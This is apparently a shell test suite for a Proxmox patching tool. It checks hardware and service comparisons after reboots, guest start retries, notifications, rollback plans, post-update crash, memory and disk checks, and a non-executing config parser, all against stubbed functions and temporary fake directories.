   "$(hw_c 'rm -r $HR/sys/bus/pci/devices/0000:01:00.0')/$(hw_c 'rm -r $HR/sys/bus/pci/devices/0000:02:00.1')/$(hw_c 'hw_pci 0000:03:00.0 0300 10de 2882')"
eq "hardware: no reason to roll back: sound, SMBus (not even said), a driver that is blacklisted, a card whose VM doesn't run yet" \
   "note PCI device 8086:a0c8 has no driver any more (before: snd_hda_intel)//note PCI device 10de:2882 has no driver: nvidia is switched off in modprobe.d/" \
   "$(hw_c 'hw_pci 0000:04:00.0 0403 8086 a0c8')/$(hw_c 'hw_pci 0000:00:14.0 0c05 8086 a0a3')/$(hw_c 'hw_pci 0000:03:00.0 0300 10de 2882; echo "blacklist nvidia" >$HR/etc/modprobe.d/x.conf')/$(hw_c 'hw_pci 0000:05:00.0 0107 1000 0072')"
eq "hardware: an internal disk is gone; a USB disk; one whose controller a VM has now" \
   "lost disk O Disk (4096 GB) is gone/note USB disk Stick (31 GB) is gone/note disk O Disk (4096 GB) is gone" \
   "$(hw_c 'rm $HR/sys/block/sda')/$(hw_c 'rm $HR/sys/block/sdb')/$(hw_c 'rm $HR/sys/block/sda; hw_pci 0000:03:00.0 0300 10de 2882 vfio-pci')"
eq "hardware: USB: a printer; a stick that a guest uses; that guest waits for its key" \
   "note USB device Printer is gone/lost USB device Zigbee stick is gone (used by VM103)/note USB device Zigbee stick is gone" \
   "$(hw_c 'rm -r $HR/sys/bus/usb/devices/1-3')/$(hw_c 'rm -r $HR/sys/bus/usb/devices/1-2')/$(hw_c 'rm -r $HR/sys/bus/usb/devices/1-2' VM103)"
eq "hardware: a device file that a guest uses is gone; that guest waits for its key" "lost /dev/dri/renderD128 is gone (used by CT101)/" \
   "$(hw_c 'rm $HR/dev/dri/renderD128')/$(hw_c 'rm $HR/dev/dri/renderD128' CT101)"
# hw_w WAIT OUTPUT...: what the comparison says each time it is asked (the last one from then on)
hw_w() { ( HOST_HW_WAIT=$1 HW_PAUSE=0; shift; printf '%s\n' "$@" >"$HR/says"; echo 0 >"$HR/n"; hw_list() { echo '{}'; }
    python3() { local n; n=$(($(cat "$HR/n") + 1)); echo "$n" >"$HR/n"; [ "$1" != fail ] || return 1; { sed -n "${n}p" "$HR/says" | grep . || tail -n 1 "$HR/says"; } | sed 's/^-$//; s/;/\n/g; /^$/d'; }
    date() { cat "$HR/n"; }; hw_after && echo "fine [$HW_NOTE]" || echo "lost: $HW_LOST [$HW_NOTE]" ); }
eq "hw_after: turns up later; never; two things and a note" "fine []/lost: a is gone []/lost: a is gone, b, c is gone [d is gone]" \
   "$(hw_w 60 $'lost\ta is gone' $'lost\ta is gone' -)/$(hw_w 5 $'lost\ta is gone')/$(hw_w 5 $'lost\ta is gone;lost\tb, c is gone;note\td is gone')"
eq "hw_after: what doesn't count is waited for half a minute; a comparison that fails is no reason to roll back" \
   "fine [d is gone]|fine [could not be compared with before the update]" \
   "$(hw_w 600 $'note\td is gone')|$(hw_list() { return 1; }; HW_PAUSE=0; hw_after && echo "fine [$HW_NOTE]")"
eq "hw_before: switched off: no list is left behind" "switched off (HOST_HW_WAIT=0) none" \
   "$( : >"$HW_FILE"; HOST_HW_WAIT=0; hw_before || echo "$HW_WHY $([ -e "$HW_FILE" ] && echo old || echo none)")"
eq "check after a reboot: the hardware after the guests, before the network" "guests_start hw_after net_after" \
   "$(sed -n '/^        guests_start "/,/POSTBOOT bad/p' "$LIB/host.sh" | grep -oE 'guests_start "|hw_after "|net_after "' | tr -d ' "' | paste -sd' ')"
eq "a weekly run lists the hardware before the root snapshot, a dry run doesn't" "hw_measure host_snap_create" \
   "$(sed -n '/^# ---------- weekly run/,$p' "$LIB/host.sh" | grep -oE '\[ "\$DRY_RUN" = 1 \] \|\| hw_measure|host_snap_create &&' | sed 's/.*|| //; s/ &&//' | paste -sd' ')"
rm -rf "$HR"; unset -f hw_pci hw_disk hw_usb hw_all hw_py hw_c hw_w; unset HR HG
eq "services_lost: down before the reboot too -> not counted; newly down -> counted" "|postfix|pmgproxy postfix" \
   "$(services_lost "pmgpolicy" "pmgpolicy" | paste -sd' ')|$(services_lost "pmgpolicy" "pmgpolicy postfix" | paste -sd' ')|$(services_lost "" "pmgproxy postfix" | paste -sd' ')"
settle() { # DOWN-BEFORE N: pveproxy is still down at the first N looks -> what is left|number of looks
    ( SERVICES_PAUSE=0; looks=$(mktemp); down_for=$2; services_down() { echo x >>"$looks"; [ "$(wc -l <"$looks")" -gt "$down_for" ] || echo pveproxy; }
      echo "$(services_settle "$1")|$(wc -l <"$looks")"; rm -f "$looks" ); }
eq "services_settle: all running: one look" "|1" "$(settle "" 0)"
eq "services_settle: still starting: looks again until it runs" "|4" "$(settle "" 3)"
eq "services_settle: down for good: reported after 3 minutes" "pveproxy|19" "$(settle "" 99)"
eq "services_settle: it was down before: no waiting" "pveproxy|1" "$(settle "pveproxy" 99)"
eq "boot_failures: only what failed in the first 15 minutes, once each" "mnt-nas.mount smartd.service" \
   "$(printf '%s\n' '{"UNIT":"smartd.service","__MONOTONIC_TIMESTAMP":"41000000"}' '{"UNIT":"mnt-nas.mount","__MONOTONIC_TIMESTAMP":"95000000"}' '{"UNIT":"mnt-nas.mount","__MONOTONIC_TIMESTAMP":"99000000"}' \
      '{"UNIT":"lxcfs.service","__MONOTONIC_TIMESTAMP":"603944000000"}' '{"USER_UNIT":"x","__MONOTONIC_TIMESTAMP":"1"}' 'not json' | boot_failures | paste -sd' ')"
timers() { case ${*: -1} in clamav-freshclam-once.service) echo clamav-freshclam-once.timer ;; both.service) echo "both.socket both.timer" ;; ssh.service) echo ssh.socket ;; *) echo ;; esac; }
eq "units_timed: the ones a timer starts; not a socket" "clamav-freshclam-once.service both.service" \
   "$(systemctl() { timers "$@"; }; units_timed ssh.service clamav-freshclam-once.service pveproxy.service both.service | paste -sd' ')"
eval "$(sed -n '/^failed_sort() {/,/^}/p' "$LIB/host.sh")"
fsort() { ( systemctl() { timers "$@"; }; fnow=$2; host_failed_units() { printf '%s' "$fnow"; }; failed_sort "$1"; echo "new=$F_NEW|known=$F_KNOWN|jobs=$F_JOBS" ); }
eq "failed_sort: nothing failed" "new=|known=|jobs=" "$(fsort "mnt-nas.mount" "")"
eq "failed_sort: a job with a timer is no reason to roll back" "new=|known=|jobs=clamav-freshclam-once.service" "$(fsort "" "clamav-freshclam-once.service")"
eq "failed_sort: a service that is new among them still is" "new=pmgproxy.service zed.service|known=mnt-nas.mount|jobs=both.service" \
   "$(fsort "mnt-nas.mount ssh.service" $'both.service\nmnt-nas.mount\npmgproxy.service\nzed.service')"
eq "failed_sort: a job that failed before too is a known one" "new=|known=clamav-freshclam-once.service|jobs=" "$(fsort "clamav-freshclam-once.service" "clamav-freshclam-once.service")"
eq "the host run starts after the main services of a Backup Server and a Mail Gateway" "" \
   "$(for s in $(product_info services pbs) $(product_info services pmg); do sed -n 's/^After=//p' "$HERE/../systemd/pve-patchpilot-host.service" | tr ' ' '\n' | grep -qxF "$s.service" || echo "$s"; done)"
eval "$(sed -n '/^guests_start() {/,/^}/p' "$LIB/host.sh")"
gst() { ( W=$(mktemp -d); g_cli() { echo fake; }; log() { echo "LOG $*"; }; GUESTS_PAUSE=0; r=$1; shift
          fake() { case $1 in status) [ -e "$W/$2" ] && echo "status: running" || echo "status: stopped" ;; start) echo x >>"$W/n$2"; [ "$(wc -l <"$W/n$2")" -ge "${r#*:}" ] || [ "$2" != "${r%:*}" ] || return 1; : >"$W/$2" ;; esac; }
          guests_start "$@"; echo "bad=$GS_BAD tries=$(cat "$W"/n* 2>/dev/null | wc -l)"; rm -rf "$W" ) | paste -sd'|'; }
eq "guests_start: nothing to start" "bad= tries=0" "$(gst 0:0)"
eq "guests_start: both start at once" "bad= tries=2" "$(gst 0:0 100 101)"
eq "guests_start: one whose storage comes later is tried again, the other is not" "LOG could not start 101 yet; trying again in a minute|LOG could not start 101 yet; trying again in a minute|bad= tries=4" "$(gst 101:3 100 101)"
eq "guests_start: one that never starts: named after 6 tries" "bad=101 tries=6" "$(gst 101:99 101 | grep -o 'bad=.*')"
unset -f settle gst guests_start
eq "every key host.sh writes into the reboot marker can be read back" "ok a b" \
   "$(f=$(mktemp); grep -A2 'kv "$MARKER"' "$LIB/host.sh" | grep -oE '"[A-Z_]+=' | tr -d '"=' | sort -u | sed "s/\$/='a b'/" >"$f"
      DOWN_BEFORE=""; conf_load marker "$f" && echo "ok $DOWN_BEFORE" || echo "$CONF_ERR"; rm -f "$f")"
eq "host_product: PVE wins over a Backup Server next to it" "pve|pbs|pmg|" \
   "$(d=$(mktemp -d); for c in pveversion proxmox-backup-manager pmgversion; do printf '#!/bin/sh\n' >"$d/$c"; chmod +x "$d/$c"; done
      r1=$(PATH=$d host_product); rm "$d/pveversion" "$d/pmgversion"; r2=$(PATH=$d host_product)
      rm "$d/proxmox-backup-manager"; printf '#!/bin/sh\n' >"$d/pmgversion"; chmod +x "$d/pmgversion"; r3=$(PATH=$d host_product); rm "$d/pmgversion"; r4=$(PATH=$d host_product)
      rm -rf "$d"; echo "$r1|$r2|$r3|$r4")"
eq "auto: ntfy only"               "ntfy"         "$(nb http://n "" auto /dev/null)"
eq "auto: ntfy + webhook"          "ntfy webhook" "$(nb http://n http://w auto /dev/null)"
eq "auto: nothing set -> pve"      "pve"          "$(nb "" "" auto /dev/null)"
eq "auto: nothing, no PVE::Notify" ""             "$(nb "" "" auto /nonexistent)"
eq "explicit list"                 "pve webhook"  "$(nb http://n "" "pve webhook" /dev/null)"
eq "explicit empty = none"         ""             "$(nb http://n "" "" /dev/null)"
eq "none = no backend"           ""             "$(nb http://n http://w none /dev/null)"
eq "none: silent, no warning"      "" "$( (DRY_RUN=0; NOTIFY_BACKENDS=none; log() { echo "$*"; }; notify T low x b) )"
eq "pve severity" "error error notice notice info info" "$(for p in high 5 default 3 low 1; do pve_severity "$p"; done | paste -sd' ')"
eq "webhook json" '{"title": "T \"q\"", "message": "a\nb", "priority": "high", "severity": "error", "tags": ["package", "x"], "host": "H"}' \
    "$(webhook_json 'T "q"' high package,x $'a\nb' | python3 -I -c 'import json,sys; d=json.load(sys.stdin); d["host"]="H"; print(json.dumps(d))')"
nd() { ( SENT=$(mktemp); DRY_RUN=0; log() { printf 'LOG %s\n' "$*" >>"$SENT"; }
         notify_ntfy() { printf 'ntfy %s|%s|%s|%s\n' "$1" "$2" "$3" "${#4}" >>"$SENT"; }
         notify_pve() { printf 'pve %s|%s|%s\n' "$1" "$2" "${#3}" >>"$SENT"; }
         notify_webhook() { printf 'webhook %s|%s|%s|%s\n' "$1" "$2" "$3" "${#4}" >>"$SENT"; }
         NOTIFY_BACKENDS=$1 NTFY_MAX_BYTES=5 notify "T" high tag "0123456789"; paste -sd';' "$SENT"; rm -f "$SENT" ); }
eq "notify fans out + truncates" "ntfy T|high|tag|5;pve T|high|5;webhook T|high|tag|5" "$(nd "ntfy pve webhook")"
eq "notify: unknown backend warns" "LOG WARN: unknown notification backend 'pager' (NOTIFY_BACKENDS)" "$(nd pager)"
eq "notify: no backend warns" "1" "$(nd "" | grep -c 'no notification backend')"
eq "dry-run names backends" "DRY-RUN: would notify [prio=low via=pve webhook] T" "$( (DRY_RUN=1; NOTIFY_BACKENDS="pve webhook"; log() { echo "$*"; }; notify T low x b) | head -1)"
( rm -rf "$PP_PVE_DIR/notification-templates"; pve_templates_ensure )
eq "pve templates created" "{{ title }}|{{ body }}" "$(cat "$PP_PVE_DIR/notification-templates/default/pve-patchpilot-subject.txt.hbs")|$(cat "$PP_PVE_DIR/notification-templates/default/pve-patchpilot-body.txt.hbs")"
echo custom >"$PP_PVE_DIR/notification-templates/default/pve-patchpilot-body.txt.hbs"; pve_templates_ensure
eq "pve templates: admin edits kept" "custom" "$(cat "$PP_PVE_DIR/notification-templates/default/pve-patchpilot-body.txt.hbs")"

echo "== status / rollback subcommands"
F=$HERE/fixtures/status
SNAPJ=$(conf_snapshots <"$F/196.conf")
eq "snaps_newer: the two after the first, oldest first" "patchpilot-20261130-1001 manual-keep" "$(snaps_newer patchpilot-20261130-1000 <<<"$SNAPJ" | paste -sd' ')"
eq "snaps_newer: newest / unknown name / bad JSON -> nothing" "||" "$(snaps_newer manual-keep <<<"$SNAPJ")|$(snaps_newer nope <<<"$SNAPJ")|$(snaps_newer x <<<"garbage")"
eq "conf_snapshots" '[{"name": "patchpilot-20261130-1000", "snaptime": 1796030562}, {"name": "patchpilot-20261130-1001", "snaptime": 1796030624}, {"name": "manual-keep", "snaptime": 1796030625}]' "$SNAPJ"
BK='[{"volid":"local:backup/b-new","vmid":196,"content":"backup","notes":"pve-patchpilot rbtest","ctime":1796030800},
     {"volid":"local:backup/b-mine","vmid":196,"content":"backup","notes":"my own backup","ctime":1796030900},
     {"volid":"local:backup/b-other","vmid":197,"content":"backup","notes":"pve-patchpilot x","ctime":1796030950}]'
eq "rp_parse: ours only, by time" "snapshot patchpilot-20261130-1000 1796030562|snapshot patchpilot-20261130-1001 1796030624|backup local:backup/b-new 1796030800" \
    "$(printf '{"snapshots": %s, "backups": %s}' "$SNAPJ" "$BK" | rp_parse 196 | tr '\t' ' ' | paste -sd'|')"
eq "rp_parse: garbage -> nothing" "" "$(echo nope | rp_parse 196)"
eq "guest_rows: node filter, sorted, no templates" "100 CT alpha running|900 VM vm1 stopped" \
    "$(echo '[{"vmid":900,"type":"qemu","node":"pve","name":"vm1","status":"stopped"},{"vmid":100,"type":"lxc","node":"pve","name":"alpha","status":"running"},
             {"vmid":101,"type":"lxc","node":"other","name":"x","status":"running"},{"vmid":102,"type":"lxc","node":"pve","name":"tpl","status":"stopped","template":1},
             {"type":"storage","node":"pve"}]' | guest_rows pve | tr '\t' ' ' | paste -sd'|')"
SR=$(printf '102\tCT\tbeta\trunning\tpatchpilot-20261130-0335\t1\n103\tCT\tdns\trunning\tpatchpilot-20261130-0335\t3\n108\tCT\talma\tstopped\t\t0\n' |
     STATUS_TIMERS=$'guests\tTue 2026-12-01 03:31:03 CET\nhost\t' status_render "$F")
eq "status: runs" "  guests          2026-11-30 03:34 -> 03:36  4 ok, 2 updated; 1 notice(s)   (next: Tue 2026-12-01 03:31:03 CET)|  stopped-guests  never|  host            2026-11-29 05:09 -> 05:10  1 ok" "$(sed -n 2,4p <<<"$SR" | paste -sd'|')"
eq "status: guest rows" "$(tr -s " " <<<"  CT102    beta          running  updated     2026-11-30 03:35     1  patchpilot-20261130-0335              1")" "$(grep CT102 <<<"$SR" | tr -s " ")"
eq "status: never + no restore point" "$(tr -s " " <<<"  CT108    alma      stopped  never                               -                                  0")" "$(grep CT108 <<<"$SR" | tr -s " ")"
eq "status: rollback reason shown" "$(tr -s " " <<<"  CT103    dns          running  rolled-back 2026-11-30 03:36     5  patchpilot-20261130-0335              3|           -> health: http://127.0.0.1/admin/ failed")" "$(grep -A1 "^  CT103" <<<"$SR" | paste -sd'|' | tr -s " ")"
eq "status: notices" "  - CT103 dns: 2 security updates pending" "$(tail -1 <<<"$SR")"
eq "rollback plan: CT snapshot, running" "pct rollback 102 patchpilot-x --start 1" "$(GL=CT rollback_plan 102 snapshot patchpilot-x 1 local-lvm)"
eq "rollback plan: VM snapshot, stopped" "qm rollback 900 patchpilot-x --start 0" "$(GL=VM rollback_plan 900 snapshot patchpilot-x 0 "")"
eq "rollback plan: CT backup, running" "pct stop 196|pct restore 196 local:backup/v.tar.zst --force --storage local-lvm|pct start 196" "$(GL=CT rollback_plan 196 backup local:backup/v.tar.zst 1 local-lvm | paste -sd'|')"
eq "rollback plan: VM backup, stopped" "qmrestore local:backup/v.vma.zst 900 --force --storage local-lvm" "$(GL=VM rollback_plan 900 backup local:backup/v.vma.zst 0 local-lvm)"

echo "== second check: what broke in the hours after an update (secondcheck.py, secondcheck.sh)"
SC=$(mktemp -d); T0=$(date -u -d '2026-12-01 04:00' +%s)   # updated from 04:00 to 04:05, looked at again at 09:30
scpy() { TZ=UTC python3 -I "$LIB/secondcheck.py" "$@"; }
scpy info 'ct=102 name=web status=updated pkgs=12 sec=3 apps="paperless 2.1->2.2" snap=patchpilot-20261201-0400' "$T0" $((T0 + 300)) >"$SC/info"
eq "second: the update, from its result line" "CT102 web 12 paperless 2.1->2.2 patchpilot-20261201-0400" \
   "$(for k in label name pkgs apps snap; do scpy get "$SC/info" $k; done | paste -sd' ')"
eq "second: its age" "19500" "$(scpy age "$SC/info" $((T0 + 19800)))"
: >"$SC/hist"
sc() { local n; for n in before after now; do printf '%b\n' "$1" >"$SC/$n"; shift; done   # three samples -> what is wrong
       scpy compare "$SC/info" "$SC/before" "$SC/after" "$SC/now" "$SC/hist" 90 $((T0 + 19800)) | cut -f3- | paste -sd'|'; }
eq "second: crash loops: a service and a container; two restarts are none" \
   "service a.service keeps crashing: restarted by itself 8 times since the update|container app keeps crashing: restarted by itself 4 times since the update" \
   "$(sc "" "svc a.service 1" "svc a.service 9\nsvc b.service 2\nctr app 4")"
eq "second: the old version crashed even more often: no news" "" "$(sc "svc a.service 30" "" "svc a.service 12")"
eq "second: a counter that began again" "service a.service keeps crashing: restarted by itself 4 times since the update" "$(sc "" "svc a.service 9" "svc a.service 4")"
eq "second: out of memory" "it ran out of memory: processes were killed once since the update" "$(sc "oom 0" "oom 0" "oom 1")"
eq "second: it ran out of memory before the update too: no news" "" "$(sc "oom 5" "oom 5" "oom 6")"
eq "second: memory nearly full, and what uses it" "its memory is nearly full: 95% of 977 MiB (50% before the update); the largest processes: java 781 MiB" \
   "$(sc "mem 1000000 500000" "mem 1000000 520000" "mem 1000000 950000\ntop 800000 java")"
eq "second: ...a part of it in swap counts too" "its memory is nearly full: 98% of 977 MiB (50% before the update); the largest processes: java 781 MiB; 98 MiB is in swap" \
   "$(sc "mem 1000000 500000 0" "mem 1000000 520000 0" "mem 1000000 880000 100000\ntop 800000 java")"
eq "second: ...what was in swap before the update too is no news" "" "$(sc "mem 1000000 500000 400000" "mem 1000000 500000 0" "mem 1000000 600000 390000")"
eq "second: always was that full: no news" "" "$(sc "mem 1000000 920000" "mem 1000000 900000" "mem 1000000 950000")"
schist() { python3 -I -c 'import json, sys   # Proxmox history: 40% until the update, then so many points more every hour
t0, rate = int(sys.argv[1]), float(sys.argv[2])
print(json.dumps([{"time": t, "maxmem": 1000, "mem": 10 * (40 + max(0, t - t0 - 300) / 3600 * rate)} for t in range(t0 - 86400, t0 + 19800, 60)]))' "$T0" "$1" >"$SC/hist"; }
schist 5
eq "second: memory growing hour after hour" \
   "its memory use keeps growing: at most 40% in the day before the update, 66% of 977 MiB now, about 5 points more every hour: full in about 7 hours" \
   "$(sc "mem 1000000 400000" "mem 1000000 400000" "mem 1000000 670000")"
eq "second: ...but the guest itself says it is cache: no news" "" "$(sc "mem 1000000 400000" "mem 1000000 400000" "mem 1000000 420000")"
schist 0.5
eq "second: a little more every hour is normal" "" "$(sc "mem 1000000 400000" "mem 1000000 400000" "mem 1000000 430000")"
: >"$SC/hist"
eq "second: disk over the limit" "disk / is 93% full, 2.1 GiB free (70% right after the update)" "$(sc "" "disk\t/\t70\t9000" "disk\t/\t93\t2100")"
eq "second: disk already over it: the nightly run says so" "" "$(sc "" "disk\t/\t92\t2500" "disk\t/\t93\t2100")"
eq "second: disk filling up" "disk /var lib fills up: 37.1 GiB more since the update, 21.5 GiB free: full in about 3 hours at this rate" \
   "$(sc "" "disk\t/var lib\t40\t60000" "disk\t/var lib\t62\t22000")"
eq "second: slowly growing disk: no news" "" "$(sc "" "disk\t/\t40\t60000" "disk\t/\t46\t54000")"
eq "second: nothing known: nothing said, no error" "0" "$(rm -f "$SC/before" "$SC/after" "$SC/now"; scpy compare "$SC/info" "$SC/before" "$SC/after" "$SC/now" "$SC/none" 90 $((T0 + 19800)); echo $?)"
sct() { printf '%s' "$1" | scpy tasks 1000; }
eq "second: rolled back since" "rolled-back" "$(sct '[{"type":"vzrollback","starttime":2000,"status":"OK"},{"type":"vzstart","starttime":2005,"status":"OK"}]')"
eq "second: a failed rollback, or one before the update, is none" "|" "$(sct '[{"type":"vzrollback","starttime":2000,"status":"snapshot not found"}]')|$(sct '[{"type":"qmrollback","starttime":900,"status":"OK"}]')"
eq "second: someone stopped it; started again" "stopped|" \
   "$(sct '[{"type":"vzstart","starttime":1500,"status":"OK"},{"type":"vzshutdown","starttime":2000,"status":"OK"}]')|$(sct '[{"type":"qmstop","starttime":1500,"status":"OK"},{"type":"qmstart","starttime":2000,"status":"OK"}]')"
eq "second: no task list" "" "$(sct '')"
eq "second: the message" "CT102 web: updated 04:05 (12 packages; paperless 2.1->2.2) and fine then. Now, 5 hours later:
- new failed units: a.service
- lost: web 80
- it ran out of memory
Nothing was changed. If the update caused it, go back to before it: pve-patchpilot rollback 102 patchpilot-20261201-0400 (or in Proxmox: CT102 > Snapshots > patchpilot-20261201-0400 > Rollback). Everything written to CT102 since 04:00 is lost then, including app data. Tag it patchpilot-notify afterwards, or the next nightly run installs the same update again." \
   "$(printf 'new failed units: a.service; lost: web 80\nit ran out of memory\n' | scpy message "$SC/info" $((T0 + 19800)) snapshot "$T0" patchpilot-notify)"
eq "second: the message when the snapshot is gone" "Nothing was changed. The restore point from before the update (patchpilot-20261201-0400) is gone, so there is nothing to roll back to." \
   "$(echo x | scpy message "$SC/info" $((T0 + 19800)) gone 0 patchpilot-notify | tail -n 1)"
# the whole thing against a stub guest: $SC/guest = its sample, $SC/health = what the health check finds
scrun() { ( SECOND_DIR=$SC/state; RUN_DIR=$SC/run; DRY_RUN=0; MODE=auto; SECOND_CHECK=1; NODE=pve; KEEP_EVIDENCE=0; RETRY_WAIT=0; PP_CONF_DIR=$SC/conf
            take_lock() { :; }; outbox_flush() { :; }; log() { echo "$*"; }; apply_tags() { :; }; wait_booted() { :; }; g_label() { echo CT; }; g_name() { echo web; }
            mktemp() { mkdir -p "$SC/run2"; echo "$SC/run2"; }; g_cfg() { [ ! -e "$SC/deleted" ]; }; g_status() { cat "$SC/power"; }; g_failed_units() { :; }
            gsh() { [ -s "$SC/guest" ] && printf '%b\n' "$(cat "$SC/guest")"; }; pvesh() { [[ $* != */tasks* ]] || cat "$SC/tasks"; }
            health_wait() { HEALTH_MSG=$(cat "$SC/health"); [ "${LOOK_ONLY:-0}" = 1 ] || HEALTH_MSG="it may change the guest"; [ -z "$HEALTH_MSG" ]; }
            restore_points() { printf 'snapshot\tpatchpilot-20261201-0400\t%s\n' "$T0"; }; notify() { printf '%s|%s|%s\n' "$1" "$2" "$4" >"$SC/sent"; }
            "$@" ); }
scnight() { # RESULT-LINE: a nightly run that ends so, five hours ago
    rm -rf "$SC/state" "$SC/run" "$SC/sent"; mkdir -p "$SC/run" "$SC/conf"; : >"$SC/health"; : >"$SC/tasks"; echo running >"$SC/power"; echo "svc a.service 0\noom 0" >"$SC/guest"
    scrun second_before 102; echo "$1" >"$SC/run/results"; scrun second_note 102
    [ -e "$SC/state/102/info.json" ] && python3 -I -c 'import json, sys, time
d = json.load(open(sys.argv[1])); d["start"] = int(time.time()) - 18300; d["end"] = d["start"] + 300; json.dump(d, open(sys.argv[1], "w"))' "$SC/state/102/info.json"; }
SCU='ct=102 name=web status=updated pkgs=3 sec=1 apps="" snap=patchpilot-20261201-0400'
scsent() { if [ -e "$SC/sent" ]; then echo sent; else echo 'no message'; fi; }
scres() { python3 -I -c 'import json, sys; d = json.load(open(sys.argv[1])); print(d["result"], d["text"])' "$SC/state/102/result.json" 2>/dev/null || echo none; }
scnight "${SCU/updated/ok}"
eq "second: nothing was updated: nothing to look at again" "second check: 0 guest(s) looked at, 0 with a problem" "$(scrun cmd_second_check)"
scnight "$SCU"
eq "second: all fine: no message" "CT102 web: fine|second check: 1 guest(s) looked at, 0 with a problem|ok fine|no message" "$(scrun cmd_second_check | paste -sd'|')|$(scres)|$(scsent)"
eq "second: each update is looked at once" "second check: 0 guest(s) looked at, 0 with a problem" "$(scrun cmd_second_check)"
echo "svc a.service 7" >"$SC/guest"; echo "lost: port 80 nginx" >"$SC/health"
eq "second: --guest looks again; --dry-run keeps nothing" "second check: 1 guest(s) looked at, 1 with a problem|ok fine" "$(scrun cmd_second_check --guest 102 --dry-run | tail -n 1)|$(scres)"
scrun cmd_second_check --guest 102 >/dev/null
eq "second: a problem: one message, high priority" "pve second check: CT102 web has a problem since its update|high|1|1" "$(head -n 1 "$SC/sent" | cut -d'|' -f1,2)|$(grep -c '^- lost: port 80 nginx$' "$SC/sent")|$(grep -c 'a.service keeps crashing: restarted by itself 7 times' "$SC/sent")"
eq "second: ...and kept for the status" "problem lost: port 80 nginx; service a.service keeps crashing: restarted by itself 7 times since the update" "$(scres)"
eq "second: ...apart from it, what only this check can see (for test guests)" "service a.service keeps crashing: restarted by itself 7 times since the update" "$(scrun second_get 102 own)"
eq "second: status shows it under the guest" "1" \
   "$(mkdir -p "$SC/st"; cp -r "$SC/state" "$SC/st/second"; printf '102\tCT\tweb\trunning\t\t0\n' | status_render "$SC/st" | grep -cE -- '-> second check [0-9: -]+: lost: port 80 nginx; service a')"
scnight "$SCU"; echo stopped >"$SC/power"
eq "second: not running any more" "problem it is not running any more, and nobody stopped it from Proxmox" "$(scrun cmd_second_check >/dev/null; scres)"
scnight "$SCU"; echo stopped >"$SC/power"; echo '[{"type":"vzstop","starttime":9999999999,"status":"OK"}]' >"$SC/tasks"
eq "second: someone stopped it: left alone, no message" "skipped stopped since|no message" "$(scrun cmd_second_check >/dev/null; scres)|$(scsent)"
scnight "$SCU"; echo '[{"type":"vzrollback","starttime":9999999999,"status":"OK"}]' >"$SC/tasks"; echo "lost: x" >"$SC/health"
eq "second: rolled back since: left alone" "skipped rolled back since|no message" "$(scrun cmd_second_check >/dev/null; scres)|$(scsent)"
scnight "$SCU"; : >"$SC/guest"
eq "second: it hangs" "problem commands in it no longer finish (tried twice, 60 seconds each)" "$(scrun cmd_second_check >/dev/null; scres)"
scnight "$SCU"; sed -i 's/"end": [0-9]*/"end": 9999999999/' "$SC/state/102/info.json"
eq "second: updated just now: next time" "102: updated less than 2 hours ago, next time" "$(scrun cmd_second_check | head -n 1)"
touch "$SC/deleted"; scrun cmd_second_check >/dev/null
eq "second: a deleted guest is forgotten" "0" "$(find "$SC/state" -mindepth 1 | wc -l)"
eq "second: the sample script runs here, and is read back" "1 1" \
   "$( (gsh() { sh -c "$2" sh "$3"; }; GL=CT; second_sample 102 >"$SC/now"); echo "$(grep -cE '^mem [0-9]+ [0-9]+ [0-9]+$' "$SC/now") $(grep -c '^top ' "$SC/now" | sed 's/[1-3]/1/')")"
printf 'MemTotal: 1000 kB\nMemAvailable: 300 kB\nSwapTotal: 500 kB\nSwapFree: 450 kB\n' >"$SC/meminfo"; mkdir -p "$SC/cg"; echo 122880 >"$SC/cg/memory.swap.current"
smem() { PP_MEMINFO=$SC/meminfo PP_CGROUP=$SC/$2 sh -c "$SECOND_SAMPLE_SH" sh "$1" 2>/dev/null | grep '^mem'; }
eq "second: swap in use: a container's own, a VM's, a container that doesn't show it" "mem 1000 700 120|mem 1000 700 50|mem 1000 700 0" "$(smem CT cg)|$(smem VM cg)|$(smem CT none)"
rm -rf "$SC"; unset -f scpy sc schist sct scrun scnight scsent scres

echo "== config parser (ppconf.py: nothing in a config file is executed)"
PPC() { python3 -I "$LIB/ppconf.py" "$@"; }
cf() { local f; f=$(mktemp); printf '%s\n' "$2" >"$f"; PPC "$1" "$f" 2>&1 | sed "s|^$f:|L|"; rm -f "$f"; }
eq "config: HOST_CHECKS is a global list" "HOST_CHECKS=(mount:/mnt/nas 'cmd:a | b')|1" "$(cf global "HOST_CHECKS=(\"mount:/mnt/nas\" 'cmd:a | b')")|$(cf guest 'HOST_CHECKS=(a)' | grep -c 'global setting')"
eq "scalars: bare, quoted, empty, comments" "KEEP_SNAPSHOTS=2|NTFY_URL=http://x/y|PING_URL='a b'|WEBHOOK_AUTH_HEADER='Authorization: Bearer \$X'|GITHUB_TOKEN=''" \
   "$(cf global $'# c\n\nKEEP_SNAPSHOTS=2   # two\nNTFY_URL=http://x/y\nPING_URL="a b" # c\nWEBHOOK_AUTH_HEADER=\'Authorization: Bearer $X\'\nGITHUB_TOKEN=' | paste -sd'|')"
eq "list over several lines with comments" "APPS=(helper compose:/opt/a pin:/opt/b:V:o/r:minor)|CHECKS=('http://{ip}/|\"ok\":true' 'tcp:{ip}:22')" \
   "$(cf guest $'APPS=(helper   # first\n  "compose:/opt/a"\n  # a comment line\n  \'pin:/opt/b:V:o/r:minor\'\n)\nCHECKS=(\'http://{ip}/|"ok":true\' "tcp:{ip}:22")' | paste -sd'|')"
eq "empty list" "APPS=()" "$(cf guest 'APPS=()')"
eq "PIN_ACK_<VAR> pattern" "PIN_ACK_APP_VERSION=v1.2.3" "$(cf guest 'PIN_ACK_APP_VERSION=v1.2.3')"
eq "PIN_ACK_<var> with a lowercase .env variable (as the notice suggests it)" "PIN_ACK_app_version=v2.3.0" "$(cf global 'PIN_ACK_app_version=v2.3.0')"
eq "Windows line endings (CRLF) accepted" "KEEP_SNAPSHOTS=2|APPS=(helper)" \
   "$(f=$(mktemp); printf 'KEEP_SNAPSHOTS=2\r\nAPPS=(helper)\r\n' >"$f"; PPC guest "$f" 2>&1 | paste -sd'|'; rm -f "$f")"
eval "$(sed -n '/^kv() {/,/^}/p' "$LIB/host.sh")"
eq "host marker (kv): unit names with backslash escapes survive the round trip" \
   "FAILED_BEFORE='mnt-pve-nas\\x2dbackup.mount systemd-cryptsetup@luks\\x2d1.service'" \
   "$(f=$(mktemp); kv "$f" 'FAILED_BEFORE=mnt-pve-nas\x2dbackup.mount systemd-cryptsetup@luks\x2d1.service'; PPC marker "$f" 2>&1; rm -f "$f")"
